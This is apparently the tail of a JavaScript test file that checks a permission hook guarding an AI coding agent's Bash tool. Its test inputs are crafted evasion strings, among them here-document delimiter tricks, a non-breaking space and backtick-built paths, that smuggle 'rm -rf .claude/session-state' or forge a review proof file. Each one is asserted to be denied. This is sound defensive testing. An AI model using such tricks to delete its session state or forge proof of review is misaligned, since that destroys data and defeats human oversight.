  ["cat <<\"A\\\\B\"\nnote\nA\\B\nrm -rf .claude/session-state\nA\\\\B", "a delimiter Bash ends earlier than the lexer"],
  ["cat >> n.md <<'EOF' \nnote\nEOF \nrm -rf .claude/session-state\nEOF", "a non-breaking space after the delimiter"],
  ["cat >> n.md <<'EOF'\nnote\nEOF\nrm -rf .claude/session-state\nEOF", "a command between two closing lines"],
  ["tee .claude/session-state/claude-review-push.json <<'EOF'\n{}\nEOF", "tee writing a proof"],
  ["tee `cat <<'X'\n.claude/session-state/claude-review-push.json\nX\n` <<'E'\n{}\nE", "a proof path built by backticks from a here-document"],
]) {
  const result = run({ tool_name: "Bash", tool_input: { command } });
  assert.match(result.stdout, /"permissionDecision":"deny"/, `still denied: ${label}`);
}

console.log("OK - review proof guard checks passed.");
